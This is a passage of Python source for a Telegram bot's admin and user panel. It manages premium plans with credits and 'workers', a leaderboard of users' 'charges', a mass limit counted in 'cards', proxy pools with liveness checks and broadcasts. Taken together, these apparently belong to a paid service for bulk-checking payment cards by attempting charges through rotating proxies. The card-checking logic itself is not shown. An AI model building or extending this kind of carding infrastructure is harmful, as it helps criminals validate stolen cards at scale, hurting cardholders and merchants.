            f"<b>𝗟𝗲𝗮𝗱𝗲𝗿𝗯𝗼𝗮𝗿𝗱</b> {E_STAR} — <code>{period_str}</code>\n{SEP}\n\n"
            f"𝗡𝗼 𝗰𝗵𝗮𝗿𝗴𝗲𝘀 𝗳𝗼𝘂𝗻𝗱 𝗶𝗻 𝘁𝗵𝗶𝘀 𝗽𝗲𝗿𝗶𝗼𝗱",
            parse_mode="HTML",
        )
        return
    lines = []
    for i, row in enumerate(rows):
        medal = _TOP_MEDALS[i] if i < len(_TOP_MEDALS) else f"{i+1}."
        uname = row.get("username") or ""
        fname = row.get("first_name") or "User"
        display = f"@{uname}" if uname else html.escape(fname)
        hits = row["hits"]
        lines.append(f"{medal} {display} — <code>{hits}</code> 𝗰𝗵𝗮𝗿𝗴𝗲𝘀")
    board = "\n".join(lines)
    await message.reply(
        f"<b>𝗟𝗲𝗮𝗱𝗲𝗿𝗯𝗼𝗮𝗿𝗱</b> {E_STAR} — <code>{period_str}</code>\n{SEP}\n\n"
        f"{board}",
        parse_mode="HTML",
    )


async def bal_handler(message: types.Message):
    if message.from_user.id != OWNER_ID:
        return
    args = message.text.split() if message.text else []
    if len(args) < 2:
        await message.reply(
            f"<b>𝗖𝗵𝗲𝗰𝗸 𝗨𝘀𝗲𝗿</b> {E_WARN}\n{SEP}\n"
            f"➜ <code>/bal [userid]</code>",
            parse_mode="HTML",
        )
        return
    try:
        target_uid = int(args[1])
    except ValueError:
        await message.reply(
            f"<b>𝗖𝗵𝗲𝗰𝗸 𝗨𝘀𝗲𝗿</b> {E_FAIL}\n{SEP}\n"
            f"➜ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝘂𝘀𝗲𝗿𝗶𝗱",
            parse_mode="HTML",
        )
        return
    pdata = await asyncio.to_thread(get_premium, target_uid)
    if not pdata:
        await message.reply(
            f"<b>𝗖𝗵𝗲𝗰𝗸 𝗨𝘀𝗲𝗿</b> {E_WARN}\n{SEP}\n\n"
            f"{E_BOLT} <b>𝗨𝘀𝗲𝗿</b> -» <code>{target_uid}</code>\n"
            f"𝗡𝗼 𝗮𝗰𝘁𝗶𝘃𝗲 𝗽𝗹𝗮𝗻",
            parse_mode="HTML",
        )
        return
    from datetime import datetime, timezone
    exp = pdata.get("expiry", 0)
    expired = exp <= time.time()
    expiry_str = datetime.fromtimestamp(exp, tz=timezone.utc).strftime("%Y-%m-%d") if exp else "—"
    await message.reply(
        f"<b>𝗖𝗵𝗲𝗰𝗸 𝗨𝘀𝗲𝗿</b> {E_OK}\n{SEP}\n\n"
        f"{E_BOLT} <b>𝗨𝘀𝗲𝗿</b> -» <code>{target_uid}</code>\n"
        f"{E_STAR} <b>𝗣𝗹𝗮𝗻</b> -» <code>{html.escape(str(pdata.get('plan', '—')))}</code>\n"
        f"{E_BOLT} <b>𝗖𝗿𝗲𝗱𝗶𝘁𝘀</b> -» <code>{pdata.get('checks_remaining', 0)}/{pdata.get('credits', 0)}</code>\n"
        f"{E_BOLT} <b>𝗪𝗼𝗿𝗸𝗲𝗿𝘀</b> -» <code>{pdata.get('workers', 0)}</code>\n"
        f"{E_BOLT} <b>𝗘𝘅𝗽𝗶𝗿𝘆</b> -» <code>{expiry_str}</code>\n"
        f"<b>𝗦𝘁𝗮𝘁𝘂𝘀</b> -» {'𝗘𝘅𝗽𝗶𝗿𝗲𝗱' if expired else '𝗔𝗰𝘁𝗶𝘃𝗲'}",
        parse_mode="HTML",
    )


async def set_lmt_handler(message: types.Message):
    if message.from_user.id != OWNER_ID:
        return
    args = message.text.split() if message.text else []
    current = await asyncio.to_thread(_get_mass_limit)
    if len(args) < 2:
        await message.reply(
            f"<b>𝗠𝗮𝘀𝘀 𝗟𝗶𝗺𝗶𝘁</b> {E_BOLT}\n{SEP}\n\n"
            f"𝗖𝘂𝗿𝗿𝗲𝗻𝘁 ➜ <code>{current}</code>\n"
            f"𝗨𝘀𝗮𝗴𝗲 ➜ <code>/set_lmt [limit]</code>",
            parse_mode="HTML",
        )
        return
    try:
        new_limit = int(args[1])
    except ValueError:
        await message.reply(
            f"<b>𝗘𝗿𝗿𝗼𝗿</b> {E_FAIL}\n{SEP}\n\n"
            f"𝗟𝗶𝗺𝗶𝘁 𝗺𝘂𝘀𝘁 𝗯𝗲 𝗮 𝗻𝘂𝗺𝗯𝗲𝗿",
            parse_mode="HTML",
        )
        return
    if new_limit < 1:
        await message.reply(
            f"<b>𝗘𝗿𝗿𝗼𝗿</b> {E_FAIL}\n{SEP}\n\n"
            f"𝗟𝗶𝗺𝗶𝘁 𝗺𝘂𝘀𝘁 𝗯𝗲 𝗮𝘁 𝗹𝗲𝗮𝘀𝘁 𝟭",
            parse_mode="HTML",
        )
        return
    await asyncio.to_thread(db_set_setting, "mass_limit", str(new_limit))
    await message.reply(
        f"<b>𝗠𝗮𝘀𝘀 𝗟𝗶𝗺𝗶𝘁 𝗨𝗽𝗱𝗮𝘁𝗲𝗱</b> {E_OK}\n{SEP}\n\n"
        f"𝗟𝗶𝗺𝗶𝘁 ➜ <code>{new_limit}</code> 𝗰𝗮𝗿𝗱𝘀",
        parse_mode="HTML",
    )


async def log_wp_handler(message: types.Message):
    if message.from_user.id != OWNER_ID:
        return
    args = message.text.split() if message.text else []
    current = get_settings().get("wp_logging", True)
    if len(args) < 2 or args[1].lower() not in ("on", "off"):
        state = "𝗢𝗡" if current else "𝗢𝗙𝗙"
        await message.reply(
            f"<b>𝗪𝗵𝗼𝗽 𝗟𝗼𝗴𝗴𝗶𝗻𝗴</b> {E_BOLT}\n{SEP}\n\n"
            f"𝗖𝘂𝗿𝗿𝗲𝗻𝘁 ➜ <code>{state}</code>\n"
            f"𝗨𝘀𝗮𝗴𝗲 ➜ <code>/log_wp on|off</code>",
            parse_mode="HTML",
        )
        return
    new_state = args[1].lower() == "on"
    await asyncio.to_thread(set_setting, "wp_logging", new_state)
    state = "𝗢𝗡" if new_state else "𝗢𝗙𝗙"
    await message.reply(
        f"<b>𝗪𝗵𝗼𝗽 𝗟𝗼𝗴𝗴𝗶𝗻𝗴 𝗨𝗽𝗱𝗮𝘁𝗲𝗱</b> {E_OK}\n{SEP}\n\n"
        f"𝗟𝗼𝗴𝗴𝗶𝗻𝗴 ➜ <code>{state}</code>",
        parse_mode="HTML",
    )


async def addp_handler(message: types.Message):
    if message.from_user.id != OWNER_ID:
        return
    args = message.text.split() if message.text else []
    if len(args) < 3:
        plans = await asyncio.to_thread(get_all_plans)
        plan_lines = "\n".join(
            f"<code>{k}</code> ➜ {html.escape(p['name'])} ({p['days']}d, {p['workers']}w, "
            f"{p['credits']} cr/day, {html.escape(str(p['price']))})"
            for k, p in plans.items()
        ) or "<i>𝗡𝗼 𝗽𝗹𝗮𝗻𝘀</i>"
        await message.reply(
            f"<b>𝗔𝗱𝗱 𝗣𝗿𝗲𝗺𝗶𝘂𝗺</b> {E_BOLT}\n{SEP}\n\n"
            f"𝗨𝘀𝗮𝗴𝗲 ➜ <code>/addp [plan] [userid]</code>\n\n"
            f"{E_SPARKLE} <b>𝗣𝗹𝗮𝗻𝘀</b>\n{plan_lines}",
            parse_mode="HTML",
        )
        return

    plan_key = args[1].strip().lower()
    plan = await asyncio.to_thread(get_plan, plan_key)
    if not plan:
        await message.reply(
            f"<b>𝗘𝗿𝗿𝗼𝗿</b> {E_FAIL}\n{SEP}\n\n"
            f"𝗨𝗻𝗸𝗻𝗼𝘄𝗻 𝗽𝗹𝗮𝗻 ➜ <code>{html.escape(plan_key)}</code>",
            parse_mode="HTML",
        )
        return

    if not args[2].isdigit():
        await message.reply(
            f"<b>𝗘𝗿𝗿𝗼𝗿</b> {E_FAIL}\n{SEP}\n\n"
            f"𝗨𝘀𝗲𝗿 𝗜𝗗 𝗺𝘂𝘀𝘁 𝗯𝗲 𝗮 𝗻𝘂𝗺𝗯𝗲𝗿",
            parse_mode="HTML",
        )
        return

    user_id = int(args[2])
    from datetime import datetime, timezone, timedelta
    expiry = datetime.now(tz=timezone.utc) + timedelta(days=plan["days"])
    payload = premium_payload_from_plan(plan, expiry.timestamp(), plan_key=plan_key)
    await asyncio.to_thread(save_premium, user_id, payload)
    expiry_str = expiry.strftime("%Y-%m-%d %H:%M:%S")

    await message.reply(
        f"<b>𝗣𝗿𝗲𝗺𝗶𝘂𝗺 𝗔𝗱𝗱𝗲𝗱</b> {E_OK}\n{E_SPARKLE}\n{SEP}\n\n"
        f"𝗨𝘀𝗲𝗿 ➜ <code>{user_id}</code>\n"
        f"𝗣𝗹𝗮𝗻 ➜ <code>{html.escape(plan['name'])}</code>\n"
        f"𝗗𝗮𝘆𝘀 ➜ <code>{plan['days']}</code>\n"
        f"𝗪𝗼𝗿𝗸𝗲𝗿𝘀 ➜ <code>{plan['workers']}</code>\n"
        f"𝗖𝗿𝗲𝗱𝗶𝘁𝘀 / 𝗱𝗮𝘆 ➜ <code>{plan['credits']}</code>\n"
        f"𝗣𝗿𝗶𝗰𝗲 ➜ <code>{html.escape(str(plan['price']))}</code>\n"
        f"𝗘𝘅𝗽𝗶𝗿𝘆 ➜ <code>{expiry_str}</code>",
        parse_mode="HTML",
    )

    try:
        addp_dur = f"1 day" if plan['days'] == 1 else f"{plan['days']} days"
        await message.bot.send_message(
            user_id,
            f"{E_OK} <b>𝗣𝗿𝗲𝗺𝗶𝘂𝗺 𝗔𝗰𝘁𝗶𝘃𝗮𝘁𝗲𝗱</b> — {html.escape(plan['name'])}\n{SEP}\n\n"
            f"{E_STAR} <b>𝗣𝗹𝗮𝗻</b> {E_ARROW} {html.escape(plan['name'])}\n"
            f"{E_BOLT} <b>𝗗𝘂𝗿𝗮𝘁𝗶𝗼𝗻</b> {E_ARROW} {addp_dur}\n"
            f"{E_BOLT} <b>𝗪𝗼𝗿𝗸𝗲𝗿𝘀</b> {E_ARROW} {plan['workers']}\n"
            f"{E_LOADING} <b>𝗖𝗿𝗲𝗱𝗶𝘁𝘀</b> {E_ARROW} {plan['credits']}/day\n"
            f"{E_BOLT} <b>𝗘𝘅𝗽𝗶𝗿𝘆</b> {E_ARROW} {expiry_str}\n\n"
            f"{E_OK} 𝗔𝗰𝘁𝗶𝘃𝗲",
            parse_mode="HTML",
        )
    except Exception:
        pass


async def rmp_handler(message: types.Message):
    if message.from_user.id != OWNER_ID:
        return
    args = message.text.split() if message.text else []
    if len(args) < 2 or not args[1].isdigit():
        await message.reply(
            f"<b>𝗥𝗲𝗺𝗼𝘃𝗲 𝗣𝗿𝗲𝗺𝗶𝘂𝗺</b> {E_BOLT}\n{SEP}\n\n"
            f"𝗨𝘀𝗮𝗴𝗲 ➜ <code>/rmp [userid]</code>",
            parse_mode="HTML",
        )
        return

    user_id = int(args[1])
    pdata = await asyncio.to_thread(get_premium, user_id)
    if not pdata:
        await message.reply(
            f"<b>𝗡𝗼𝘁 𝗣𝗿𝗲𝗺𝗶𝘂𝗺</b> {E_WARN}\n{SEP}\n\n"
            f"𝗨𝘀𝗲𝗿 ➜ <code>{user_id}</code>",
            parse_mode="HTML",
        )
        return

    await asyncio.to_thread(delete_premium, user_id)
    await message.reply(
        f"<b>𝗣𝗿𝗲𝗺𝗶𝘂𝗺 𝗥𝗲𝗺𝗼𝘃𝗲𝗱</b> {E_OK}\n{SEP}\n\n"
        f"𝗨𝘀𝗲𝗿 ➜ <code>{user_id}</code>",
        parse_mode="HTML",
    )

    try:
        await message.bot.send_message(
            user_id,
            f"<b>𝗣𝗿𝗲𝗺𝗶𝘂𝗺 𝗥𝗲𝗺𝗼𝘃𝗲𝗱</b> {E_WARN}\n{SEP}\n\n"
            f"𝗬𝗼𝘂𝗿 𝗽𝗿𝗲𝗺𝗶𝘂𝗺 𝗮𝗰𝗰𝗲𝘀𝘀 𝗵𝗮𝘀 𝗯𝗲𝗲𝗻 𝗿𝗲𝗺𝗼𝘃𝗲𝗱",
            parse_mode="HTML",
        )
    except Exception:
        pass


async def _sys_proxy_add_bulk(message: types.Message, raw_text: str):
    current = await asyncio.to_thread(_get_system_proxies)
    proxy_list = _parse_proxy_lines(raw_text)
    if not proxy_list:
        await message.reply(
            f"<b>𝗦𝘆𝘀𝘁𝗲𝗺 𝗣𝗿𝗼𝘅𝘆</b> {E_FAIL}\n{SEP}\n\n"
            f"{E_BOLT} 𝗡𝗼 𝘃𝗮𝗹𝗶𝗱 𝗽𝗿𝗼𝘅𝗶𝗲𝘀 𝗳𝗼𝘂𝗻𝗱.\n"
            f"𝗙𝗼𝗿𝗺𝗮𝘁: <code>host:port</code> 𝗼𝗿 <code>host:port:user:pass</code>",
            parse_mode="HTML",
        )
        return
    added = []
    for p in proxy_list:
        if p not in current:
            current.append(p)
            added.append(p)
    await asyncio.to_thread(_set_system_proxies, current)
    await message.reply(
        f"<b>𝗦𝘆𝘀𝘁𝗲𝗺 𝗣𝗿𝗼𝘅𝘆</b> {E_OK}\n{SEP}\n\n"
        f"𝗔𝗱𝗱𝗲𝗱 ➜ <code>{len(added)}</code>\n"
        f"𝗧𝗼𝘁𝗮𝗹 ➜ <code>{len(current)}</code>",
        parse_mode="HTML",
    )


async def sys_proxy_handler(message: types.Message):
    if message.from_user.id != OWNER_ID:
        return

    if message.reply_to_message and message.reply_to_message.document:
        try:
            file_info = await message.bot.get_file(message.reply_to_message.document.file_id)
            raw = await message.bot.download_file(file_info.file_path)
            data = raw.read() if hasattr(raw, "read") else b""
            text = data.decode("utf-8", errors="ignore")
        except Exception:
            await message.reply(
                f"<b>𝗦𝘆𝘀𝘁𝗲𝗺 𝗣𝗿𝗼𝘅𝘆</b> {E_FAIL}\n{SEP}\n\n"
                f"{E_BOLT} 𝗙𝗮𝗶𝗹𝗲𝗱 𝘁𝗼 𝗿𝗲𝗮𝗱 𝗳𝗶𝗹𝗲.",
                parse_mode="HTML",
            )
            return
        await _sys_proxy_add_bulk(message, text)
        return

    args = message.text.split() if message.text else []
    current = await asyncio.to_thread(_get_system_proxies)

    if len(args) < 2:
        if not current:
            plist = "<i>𝗡𝗼 𝘀𝘆𝘀𝘁𝗲𝗺 𝗽𝗿𝗼𝘅𝗶𝗲𝘀</i>"
        else:
            plist = "\n".join(
                f"<code>{idx}.</code> <code>{html.escape(p)}</code>"
                for idx, p in enumerate(current, 1)
            )
        await message.reply(
            f"<b>𝗦𝘆𝘀𝘁𝗲𝗺 𝗣𝗿𝗼𝘅𝘆</b> {E_BOLT}\n{SEP}\n\n"
            f"{plist}\n\n"
            f"<code>/sys_proxy add host:port:user:pass</code>\n"
            f"<code>/sys_proxy add</code> + 𝗺𝘂𝗹𝘁𝗶𝗽𝗹𝗲 𝗹𝗶𝗻𝗲𝘀\n"
            f"<code>/sys_proxy</code> 𝗿𝗲𝗽𝗹𝘆 𝘁𝗼 <code>.txt</code>\n"
            f"<code>/sys_proxy remove 1</code>\n"
            f"<code>/sys_proxy clear</code>",
            parse_mode="HTML",
        )
        return

    action = args[1].lower()

    if action == "add":
        full_text = (message.text or "").split(None, 2)
        body = full_text[2] if len(full_text) > 2 else ""
        await _sys_proxy_add_bulk(message, body)

    elif action == "remove" and len(args) >= 3 and args[2].isdigit():
        idx = int(args[2]) - 1
        if 0 <= idx < len(current):
            removed = current.pop(idx)
            await asyncio.to_thread(_set_system_proxies, current)
            await message.reply(
                f"<b>𝗦𝘆𝘀𝘁𝗲𝗺 𝗣𝗿𝗼𝘅𝘆</b> {E_OK}\n{SEP}\n\n"
                f"𝗥𝗲𝗺𝗼𝘃𝗲𝗱 ➜ <code>{html.escape(removed)}</code>\n"
                f"𝗥𝗲𝗺𝗮𝗶𝗻𝗶𝗻𝗴 ➜ <code>{len(current)}</code>",
                parse_mode="HTML",
            )
        else:
            await message.reply(
                f"<b>𝗦𝘆𝘀𝘁𝗲𝗺 𝗣𝗿𝗼𝘅𝘆</b> {E_FAIL}\n{SEP}\n\n"
                f"𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗶𝗻𝗱𝗲𝘅",
                parse_mode="HTML",
            )

    elif action == "clear":
        await asyncio.to_thread(_set_system_proxies, [])
        await message.reply(
            f"<b>𝗦𝘆𝘀𝘁𝗲𝗺 𝗣𝗿𝗼𝘅𝘆</b> {E_OK}\n{SEP}\n\n"
            f"𝗔𝗹𝗹 𝘀𝘆𝘀𝘁𝗲𝗺 𝗽𝗿𝗼𝘅𝗶𝗲𝘀 𝗰𝗹𝗲𝗮𝗿𝗲𝗱",
            parse_mode="HTML",
        )

    else:
        await message.reply(
            f"<b>𝗦𝘆𝘀𝘁𝗲𝗺 𝗣𝗿𝗼𝘅𝘆</b> {E_WARN}\n{SEP}\n\n"
            f"<code>/sys_proxy add host:port:user:pass</code>\n"
            f"<code>/sys_proxy add</code> + 𝗺𝘂𝗹𝘁𝗶𝗽𝗹𝗲 𝗹𝗶𝗻𝗲𝘀\n"
            f"<code>/sys_proxy</code> 𝗿𝗲𝗽𝗹𝘆 𝘁𝗼 <code>.txt</code>\n"
            f"<code>/sys_proxy remove 1</code>\n"
            f"<code>/sys_proxy clear</code>",
            parse_mode="HTML",
        )


# ── Helper: collect all known user IDs ───────────────────────────────────────

def _collect_broadcast_ids() -> list[int]:
    users: set[int] = set()
    try:
        for uid in get_all_premium().keys():
            users.add(uid)
    except Exception:
        pass
    ppath = os.path.join(_BOT_DIR, "proxies.json")
    try:
        with open(ppath) as f:
            for k in json.load(f).keys():
                users.add(int(k))
    except Exception:
        pass
    return sorted(users)


# ── /usersp — paginated user list ────────────────────────────────────────────

USERSP_PER_PAGE = 6


def _build_usersp_page(page: int) -> tuple[str, int]:
    all_prem = get_all_premium()
    entries = []
    for uid, pdata in all_prem.items():
        if isinstance(pdata, dict):
            entries.append((uid, pdata))
    entries.sort(key=lambda x: -x[1].get("expiry", 0))
    total = len(entries)
    total_pages = max(1, (total + USERSP_PER_PAGE - 1) // USERSP_PER_PAGE)
    page = max(1, min(page, total_pages))
    start = (page - 1) * USERSP_PER_PAGE
    chunk = entries[start : start + USERSP_PER_PAGE]
    end_idx = min(start + USERSP_PER_PAGE, total)

    lines = [
        f"<b>𝗣𝗿𝗲𝗺𝗶𝘂𝗺 𝗨𝘀𝗲𝗿𝘀</b> {E_BOLT}\n{SEP}\n\n"
        f"<b>𝗧𝗼𝘁𝗮𝗹</b> ➜ <code>{total}</code>\n"
        f"<b>𝗦𝗵𝗼𝘄𝗶𝗻𝗴</b> ➜ <code>{start + 1}-{end_idx}</code>\n"
    ]
    for i, (uid, pdata) in enumerate(chunk, start=start + 1):
        plan_name = html.escape(str(pdata.get("plan", "—")))
        remaining = pdata.get("checks_remaining", 0)
        lines.append(
            f"\n<b>#{i}</b>\n"
            f"<b>𝗜𝗗</b> ➜ <code>{uid}</code>\n"
            f"<b>𝗣𝗹𝗮𝗻</b> ➜ <code>{plan_name}</code>\n"
            f"<b>𝗖𝗿𝗲𝗱𝗶𝘁𝘀</b> ➜ <code>{remaining}</code>"
        )
    return "\n".join(lines), total_pages


def _usersp_keyboard(viewer_id: int, page: int, total_pages: int) -> dict:
    prev_data = f"usersp:{viewer_id}:{page - 1}" if page > 1 else "usersp:noop"
    next_data = f"usersp:{viewer_id}:{page + 1}" if page < total_pages else "usersp:noop"
    return {
        "inline_keyboard": [
            [
                {
                    "text": "◀ 𝗣𝗿𝗲𝘃",
                    "callback_data": prev_data,
                    "icon_custom_emoji_id": "5445408306669582934",
                },
                {
                    "text": f"{page}/{total_pages}",
                    "callback_data": "usersp:noop",
                },
                {
                    "text": "𝗡𝗲𝘅𝘁 ▶",
                    "callback_data": next_data,
                    "icon_custom_emoji_id": "5445408306669582934",
                },
            ],
            [
                {
                    "text": "𝗕𝗮𝗰𝗸",
                    "callback_data": "joined_back",
                    "style": "success",
                    "icon_custom_emoji_id": "5445408306669582934",
                }
            ],
        ]
    }


async def usersp_handler(message: types.Message):
    if message.from_user.id != OWNER_ID:
        return
    text, total_pages = _build_usersp_page(1)
    await message.reply(
        text,
        parse_mode="HTML",
        reply_markup=_usersp_keyboard(message.from_user.id, 1, total_pages),
    )


async def usersp_page_callback(call: types.CallbackQuery):
    if call.data == "usersp:noop":
        await call.answer()
        return
    parts = call.data.split(":")
    if len(parts) != 3:
        await call.answer()
        return
    viewer_id = int(parts[1])
    if call.from_user.id != viewer_id:
        await call.answer("⛔ 𝗡𝗼𝘁 𝘆𝗼𝘂𝗿 𝗽𝗮𝗻𝗲𝗹", show_alert=True)
        return
    page = int(parts[2])
    text, total_pages = _build_usersp_page(page)
    page = max(1, min(page, total_pages))
    await call.answer()
    try:
        await call.message.edit_text(
            text,
            parse_mode="HTML",
            reply_markup=_usersp_keyboard(viewer_id, page, total_pages),
        )
    except Exception:
        pass


# ── /stats — bot statistics ──────────────────────────────────────────────────

async def stats_handler(message: types.Message):
    if message.from_user.id != OWNER_ID:
        return
    all_prem = await asyncio.to_thread(get_all_premium)
    plans = await asyncio.to_thread(get_all_plans)
    total_users = len(all_prem)
    now = time.time()
    active = 0
    plan_counts: dict[str, int] = {}
    for p in all_prem.values():
        if not isinstance(p, dict):
            continue
        if p.get("expiry", 0) > now:
            active += 1
            pname = str(p.get("plan", "Unknown"))
            plan_counts[pname] = plan_counts.get(pname, 0) + 1
    expired = total_users - active

    plan_lines = "\n".join(
        f"{E_BOLT} <b>{html.escape(name)}</b> ➜ <code>{count}</code>"
        for name, count in sorted(plan_counts.items())
    ) if plan_counts else f"{E_WARN} 𝗡𝗼 𝗮𝗰𝘁𝗶𝘃𝗲 𝗽𝗹𝗮𝗻𝘀"

    text = (
        f"<b>𝗕𝗼𝘁 𝗦𝘁𝗮𝘁𝗶𝘀𝘁𝗶𝗰𝘀</b> {E_SPARKLE}\n"
        f"{SEP}\n\n"
        f"{E_SPARKLE} <b>𝗢𝘃𝗲𝗿𝘃𝗶𝗲𝘄</b>\n"
        f"<b>𝗧𝗼𝘁𝗮𝗹 𝗨𝘀𝗲𝗿𝘀</b> ➜ <code>{total_users}</code>\n"
        f"<b>𝗔𝗰𝘁𝗶𝘃𝗲</b> ➜ <code>{active}</code>\n"
        f"<b>𝗘𝘅𝗽𝗶𝗿𝗲𝗱</b> ➜ <code>{expired}</code>\n\n"
        f"{E_STAR} <b>𝗔𝗰𝘁𝗶𝘃𝗲 𝗣𝗹𝗮𝗻𝘀</b>\n"
        f"{plan_lines}"
    )
    await message.reply(text, parse_mode="HTML", reply_markup=back_button)


# ── /broad — broadcast to all users ──────────────────────────────────────────

async def broad_handler(message: types.Message):
    if message.from_user.id != OWNER_ID:
        return

    args = message.text.split(maxsplit=1) if message.text else []
    text_payload = args[1].strip() if len(args) > 1 else ""
    reply_msg = message.reply_to_message

    if not text_payload and not reply_msg:
        await message.reply(
            f"<b>𝗕𝗿𝗼𝗮𝗱𝗰𝗮𝘀𝘁</b> {E_BOLT}\n"
            f"{SEP}\n\n"
            f"<b>𝗨𝘀𝗮𝗴𝗲</b> ➜ <code>/broad [message]</code>\n"
            f"<b>𝗢𝗿</b> ➜ 𝗥𝗲𝗽𝗹𝘆 𝘁𝗼 𝗮𝗻𝘆 𝗺𝗲𝘀𝘀𝗮𝗴𝗲 𝘄𝗶𝘁𝗵 <code>/broad</code>",
            parse_mode="HTML",
        )
        return

    user_ids = _collect_broadcast_ids()
    total = len(user_ids)

    status_msg = await message.reply(
        f"<b>𝗕𝗿𝗼𝗮𝗱𝗰𝗮𝘀𝘁𝗶𝗻𝗴</b> {E_BOLT}\n"
        f"{SEP}\n\n"
        f"<b>𝗧𝗼𝘁𝗮𝗹</b> ➜ <code>{total}</code>",
        parse_mode="HTML",
    )

    sent = 0
    failed = 0
    for uid in user_ids:
        try:
            if reply_msg:
                await bot.copy_message(
                    chat_id=uid,
                    from_chat_id=reply_msg.chat.id,
                    message_id=reply_msg.message_id,
                )
            else:
                try:
                    await bot.send_message(uid, text_payload, parse_mode="HTML")
                except Exception:
                    await bot.send_message(uid, html.escape(text_payload))
            sent += 1
        except Exception:
            failed += 1
        await asyncio.sleep(0.05)

    done_text = (
        f"<b>𝗕𝗿𝗼𝗮𝗱𝗰𝗮𝘀𝘁 𝗖𝗼𝗺𝗽𝗹𝗲𝘁𝗲</b> {E_OK}\n"
        f"{SEP}\n\n"
        f"{E_SPARKLE} <b>𝗧𝗼𝘁𝗮𝗹</b> ➜ <code>{total}</code>\n"
        f"{E_OK} <b>𝗦𝗲𝗻𝘁</b> ➜ <code>{sent}</code>\n"
        f"{E_FAIL} <b>𝗙𝗮𝗶𝗹𝗲𝗱</b> ➜ <code>{failed}</code>"
    )
    try:
        await status_msg.edit_text(done_text, parse_mode="HTML")
    except Exception:
        await message.reply(done_text, parse_mode="HTML")


MAX_PROXY_DISPLAY = 10


async def _proxy_text(uid: int) -> str:
    proxies = await asyncio.to_thread(get_user_proxies, uid)
    E_PXY = '<tg-emoji emoji-id="4906943755644306322">🔌</tg-emoji>'
    if not proxies:
        return (
            f"<b>𝗣𝗿𝗼𝘅𝘆</b> {E_PXY}\n{SEP}\n\n"
            f"{E_WARN} 𝗡𝗼 𝗽𝗿𝗼𝘅𝗶𝗲𝘀 𝘀𝗲𝘁."
        )
    shown = proxies[:MAX_PROXY_DISPLAY]
    lines = []
    for i, p in enumerate(shown, 1):
        lines.append(f"{E_BOLT} <code>{i}.</code> <code>{html.escape(p)}</code>")
    text = (
        f"<b>𝗣𝗿𝗼𝘅𝘆</b> {E_PXY} ({len(proxies)})\n{SEP}\n\n"
        + "\n".join(lines)
    )
    if len(proxies) > MAX_PROXY_DISPLAY:
        text += f"\n\n{E_WARN} 𝗦𝗵𝗼𝘄𝗶𝗻𝗴 {MAX_PROXY_DISPLAY}/{len(proxies)}"
    return text


proxy_buttons = {
    "inline_keyboard": [
        [
            {
                "text": "𝗔𝗱𝗱",
                "callback_data": "pxy:add",
                "style": "success",
                "icon_custom_emoji_id": "5296587908906511469",
            },
            {
                "text": "𝗥𝗲𝗺𝗼𝘃𝗲",
                "callback_data": "pxy:remove",
                "style": "danger",
                "icon_custom_emoji_id": "4915853119839011973",
            },
        ],
        [
            {
                "text": "𝗘𝘅𝗶𝘁",
                "callback_data": "pxy:exit",
                "style": "danger",
                "icon_custom_emoji_id": "4915853119839011973",
            },
        ],
    ]
}


async def proxy_handler(message: types.Message):
    if not await _require_plan(message):
        return
    uid = message.from_user.id
    await message.reply(
        await _proxy_text(uid),
        parse_mode="HTML",
        reply_markup=proxy_buttons,
    )


async def callback_pxy_add(call: types.CallbackQuery, state: FSMContext):
    await call.answer()
    await ProxyStates.waiting_add.set()
    await call.message.edit_text(
        f"<b>𝗔𝗱𝗱 𝗣𝗿𝗼𝘅𝘆</b> {E_BOLT}\n{SEP}\n\n"
        f"{E_BOLT} 𝗦𝗲𝗻𝗱 𝗽𝗿𝗼𝘅𝘆 𝗶𝗻 𝗳𝗼𝗿𝗺𝗮𝘁:\n"
        f"<code>host:port</code>\n"
        f"<code>host:port:user:pass</code>\n\n"
        f"{E_BOLT} 𝗠𝘂𝗹𝘁𝗶𝗽𝗹𝗲 𝗽𝗿𝗼𝘅𝗶𝗲𝘀 (𝗼𝗻𝗲 𝗽𝗲𝗿 𝗹𝗶𝗻𝗲) 𝗼𝗿 𝘀𝗲𝗻𝗱 <code>.txt</code> 𝗳𝗶𝗹𝗲",
        parse_mode="HTML",
    )


def _parse_proxy_lines(text: str) -> list[str]:
    proxies = []
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        parts = line.split(":")
        if len(parts) in (2, 4):
            proxies.append(line)
    return proxies


async def _add_proxies_bulk(message: types.Message, raw_text: str):
    uid = message.from_user.id
    proxy_list = _parse_proxy_lines(raw_text)
    if not proxy_list:
        await message.reply(
            f"<b>𝗔𝗱𝗱 𝗣𝗿𝗼𝘅𝘆</b> {E_FAIL}\n{SEP}\n\n"
            f"{E_BOLT} 𝗡𝗼 𝘃𝗮𝗹𝗶𝗱 𝗽𝗿𝗼𝘅𝗶𝗲𝘀 𝗳𝗼𝘂𝗻𝗱.\n"
            f"𝗙𝗼𝗿𝗺𝗮𝘁: <code>host:port</code> 𝗼𝗿 <code>host:port:user:pass</code>",
            parse_mode="HTML",
            reply_markup=proxy_buttons,
        )
        return

    if len(proxy_list) == 1:
        proxy_str = proxy_list[0]
        checking = await message.reply(
            f"<b>𝗩𝗮𝗹𝗶𝗱𝗮𝘁𝗶𝗻𝗴</b> {E_LOADING}\n{SEP}\n"
            f"𝗖𝗵𝗲𝗰𝗸𝗶𝗻𝗴 𝗽𝗿𝗼𝘅𝘆…",
            parse_mode="HTML",
        )
        result = await validate_proxy(proxy_str)
        if result["status"] == "Alive":
            await asyncio.to_thread(add_user_proxy, uid, proxy_str)
            ip_display = result.get("ip") or "N/A"
            ping = result.get("response_time") or "N/A"
            await checking.edit_text(
                f"<b>𝗣𝗿𝗼𝘅𝘆 𝗔𝗱𝗱𝗲𝗱</b> {E_OK}\n{SEP}\n\n"
                f"{E_BOLT} 𝗣𝗿𝗼𝘅𝘆 -» <code>{html.escape(proxy_str)}</code>\n"
                f"{E_BOLT} 𝗜𝗣 -» <code>{html.escape(str(ip_display))}</code>\n"
                f"{E_BOLT} 𝗣𝗶𝗻𝗴 -» <code>{html.escape(str(ping))}</code>",
                parse_mode="HTML",
                reply_markup=proxy_buttons,
            )
        else:
            err = result.get("error") or "Connection failed"
            await checking.edit_text(
                f"<b>𝗣𝗿𝗼𝘅𝘆 𝗗𝗲𝗮𝗱</b> {E_FAIL}\n{SEP}\n\n"
                f"{E_BOLT} 𝗣𝗿𝗼𝘅𝘆 -» <code>{html.escape(proxy_str)}</code>\n"
                f"{E_BOLT} 𝗘𝗿𝗿𝗼𝗿 -» <code>{html.escape(str(err))}</code>",
                parse_mode="HTML",
                reply_markup=proxy_buttons,
            )
        return

    total = len(proxy_list)
